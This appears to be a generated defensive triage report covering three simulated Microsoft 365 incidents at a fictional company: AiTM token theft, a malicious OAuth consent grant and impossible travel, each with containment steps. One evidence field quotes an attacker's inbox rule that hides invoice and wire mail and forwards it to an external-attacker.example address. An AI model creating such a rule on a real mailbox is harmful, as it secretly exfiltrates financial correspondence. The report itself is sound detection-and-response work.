# Blue KQL Hunt — Incident Triage & Containment Report

- **Generated At:** `2026-12-01T19:37:03.504721Z`
- **Events Analyzed:** 8
- **Alerts Triggered:** 5
- **Prioritized Incidents:** 3

## Prioritized Incident Queue

| Incident ID | Severity | Risk Score | Affected Users | Source IPs | MITRE ATT&CK |
| --- | --- | --- | --- | --- | --- |
| INC-0001 | **CRITICAL** | 100/100 | alice.chen@contoso.com | 185.220.101.45, 45.133.1.92 | `T1114.003`, `T1539`, `T1557`, `T1564.008` |
| INC-0002 | **CRITICAL** | 100/100 | carol.diaz@contoso.com | 203.0.113.77 | `T1098.003`, `T1550.001` |
| INC-0003 | **HIGH** | 75/100 | bob.martin@contoso.com | 91.108.56.110 | `T1078.004` |

## INC-0001: alice.chen@contoso.com: AiTM Phishing / Token Theft & Session Replay, AiTM Phishing / Token Theft & Session Replay (Session Replay) (+1 more)

- **Severity:** `CRITICAL` (Risk Score: **100/100**)
- **Timeline:** `2026-11-30T09:12:10Z` to `2026-11-30T09:16:40Z`
- **Affected Users:** `alice.chen@contoso.com`
- **Source IPs:** `185.220.101.45`, `45.133.1.92`

### MITRE ATT&CK Mapping

- **T1114.003** — Email Collection: Email Forwarding Rule (*Collection*)
- **T1539** — Steal Web Session Cookie (*Credential Access*)
- **T1557** — Adversary-in-the-Middle (*Credential Access*)
- **T1564.008** — Hide Artifacts: Email Hiding Rules (*Defense Evasion*)

### Correlated Alerts

- `ALT-0002` [CRITICAL] **BKH-002 (AiTM Phishing / Token Theft & Session Replay)** at `2026-11-30T09:12:10Z` (UPN: `alice.chen@contoso.com`, IP: `185.220.101.45`) — Evidence: `{"riskDetail": "anonymizedIPAddress"}`
- `ALT-0003` [CRITICAL] **BKH-002 (AiTM Phishing / Token Theft & Session Replay (Session Replay))** at `2026-11-30T09:14:02Z` (UPN: `alice.chen@contoso.com`, IP: `45.133.1.92`) — Evidence: `{"sessionId": "sess-aitm-9981", "distinctIps": ["185.220.101.45", "45.133.1.92"], "userAgents": ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36", "python-requests/2.31.0"]}`
- `ALT-0001` [HIGH] **BKH-001 (BEC Malicious Inbox Rule or Mail Forwarding)** at `2026-11-30T09:16:40Z` (UPN: `alice.chen@contoso.com`, IP: `45.133.1.92`) — Evidence: `{"operation": "New-InboxRule", "parameters": "{\"Name\":\"Archive Invoices\",\"SubjectContainsWords\":\"invoice;wire;payment\",\"MarkAsRead\":true,\"MoveToFolder\":\"RSS Subscriptions\",\"ForwardTo\":\"billing-audit@external-attacker.example\"}"}`

### Responder Containment Plan

1. **Revoke all active Entra ID refresh tokens and sign-in sessions (Revoke-MgUserSignInSession).**  
   - *Target:* `alice.chen@contoso.com`  
   - *Rationale:* Terminates stolen AiTM session cookies and OAuth refresh tokens immediately.
2. **Immediately revoke all user sessions and refresh tokens (Revoke-MgUserSignInSession).**  
   - *Target:* `alice.chen@contoso.com`  
   - *Rationale:* Triggered by BKH-002 (AiTM Phishing / Token Theft & Session Replay).
3. **Reset user password and require FIDO2/phishing-resistant MFA re-registration.**  
   - *Target:* `alice.chen@contoso.com`  
   - *Rationale:* Triggered by BKH-002 (AiTM Phishing / Token Theft & Session Replay).
4. **Block the adversary IP/ASN in Entra ID Named Locations and Conditional Access.**  
   - *Target:* `185.220.101.45, 45.133.1.92`  
   - *Rationale:* Triggered by BKH-002 (AiTM Phishing / Token Theft & Session Replay).
5. **Disable or remove the suspicious inbox/forwarding rule via Exchange Online PowerShell (Remove-InboxRule).**  
   - *Target:* `alice.chen@contoso.com`  
   - *Rationale:* Triggered by BKH-001 (BEC Malicious Inbox Rule or Mail Forwarding).
6. **Revoke active Entra ID refresh tokens and sign-in sessions (Revoke-MgUserSignInSession).**  
   - *Target:* `alice.chen@contoso.com`  
   - *Rationale:* Triggered by BKH-001 (BEC Malicious Inbox Rule or Mail Forwarding).
7. **Audit Sent Items and Message Trace logs for unauthorized external emails.**  
   - *Target:* `alice.chen@contoso.com`  
   - *Rationale:* Triggered by BKH-001 (BEC Malicious Inbox Rule or Mail Forwarding).
8. **Export and preserve Entra ID SignInLogs, DirectoryAudits, and Unified Audit Logs (90+ day retention).**  
   - *Target:* `Users: alice.chen@contoso.com | IPs: 185.220.101.45, 45.133.1.92`  
   - *Rationale:* Ensures forensic chain-of-custody before remediation alters tenant state.

## INC-0002: carol.diaz@contoso.com: Malicious OAuth Application Consent Grant

- **Severity:** `CRITICAL` (Risk Score: **100/100**)
- **Timeline:** `2026-11-30T13:05:11Z` to `2026-11-30T13:05:11Z`
- **Affected Users:** `carol.diaz@contoso.com`
- **Source IPs:** `203.0.113.77`

### MITRE ATT&CK Mapping

- **T1098.003** — Account Manipulation: Additional Cloud Roles (*Persistence*)
- **T1550.001** — Use Alternate Authentication Material: Application Access Token (*Lateral Movement*)

### Correlated Alerts

- `ALT-0005` [CRITICAL] **BKH-004 (Malicious OAuth Application Consent Grant)** at `2026-11-30T13:05:11Z` (UPN: `carol.diaz@contoso.com`, IP: `203.0.113.77`) — Evidence: `{"activityDisplayName": "Consent to application", "grantedPermissions": "[\"Mail.ReadWrite\",\"Files.ReadWrite.All\",\"offline_access\"]"}`

### Responder Containment Plan

1. **Revoke all active Entra ID refresh tokens and sign-in sessions (Revoke-MgUserSignInSession).**  
   - *Target:* `carol.diaz@contoso.com`  
   - *Rationale:* Terminates stolen AiTM session cookies and OAuth refresh tokens immediately.
2. **Disable the Enterprise Application / Service Principal and revoke its OAuth2 permission grants.**  
   - *Target:* `carol.diaz@contoso.com`  
   - *Rationale:* Triggered by BKH-004 (Malicious OAuth Application Consent Grant).
3. **Revoke user sign-in sessions for the consenting user.**  
   - *Target:* `carol.diaz@contoso.com`  
   - *Rationale:* Triggered by BKH-004 (Malicious OAuth Application Consent Grant).
4. **Audit tenant-wide user consent settings and restrict consent to verified publishers.**  
   - *Target:* `carol.diaz@contoso.com`  
   - *Rationale:* Triggered by BKH-004 (Malicious OAuth Application Consent Grant).
5. **Export and preserve Entra ID SignInLogs, DirectoryAudits, and Unified Audit Logs (90+ day retention).**  
   - *Target:* `Users: carol.diaz@contoso.com | IPs: 203.0.113.77`  
   - *Rationale:* Ensures forensic chain-of-custody before remediation alters tenant state.

## INC-0003: bob.martin@contoso.com: Impossible Travel Sign-In Anomaly

- **Severity:** `HIGH` (Risk Score: **75/100**)
- **Timeline:** `2026-11-30T11:25:00Z` to `2026-11-30T11:25:00Z`
- **Affected Users:** `bob.martin@contoso.com`
- **Source IPs:** `91.108.56.110`

### MITRE ATT&CK Mapping

- **T1078.004** — Valid Accounts: Cloud Accounts (*Initial Access*)

### Correlated Alerts

- `ALT-0004` [HIGH] **BKH-003 (Impossible Travel Sign-In Anomaly)** at `2026-11-30T11:25:00Z` (UPN: `bob.martin@contoso.com`, IP: `91.108.56.110`) — Evidence: `{"previousIp": "198.51.100.24", "currentIp": "91.108.56.110", "previousLocation": "New York", "currentLocation": "Moscow", "distanceKm": 7510.3, "elapsedHours": 0.42, "impliedSpeedKmh": 18024.6}`

### Responder Containment Plan

1. **Revoke all active Entra ID refresh tokens and sign-in sessions (Revoke-MgUserSignInSession).**  
   - *Target:* `bob.martin@contoso.com`  
   - *Rationale:* Terminates stolen AiTM session cookies and OAuth refresh tokens immediately.
2. **Verify with the user whether either sign-in was legitimate or via corporate VPN.**  
   - *Target:* `bob.martin@contoso.com`  
   - *Rationale:* Triggered by BKH-003 (Impossible Travel Sign-In Anomaly).
3. **Revoke active sessions and enforce MFA step-up if unauthorized.**  
   - *Target:* `bob.martin@contoso.com`  
   - *Rationale:* Triggered by BKH-003 (Impossible Travel Sign-In Anomaly).
4. **Export and preserve Entra ID SignInLogs, DirectoryAudits, and Unified Audit Logs (90+ day retention).**  
   - *Target:* `Users: bob.martin@contoso.com | IPs: 91.108.56.110`  
   - *Rationale:* Ensures forensic chain-of-custody before remediation alters tenant state.
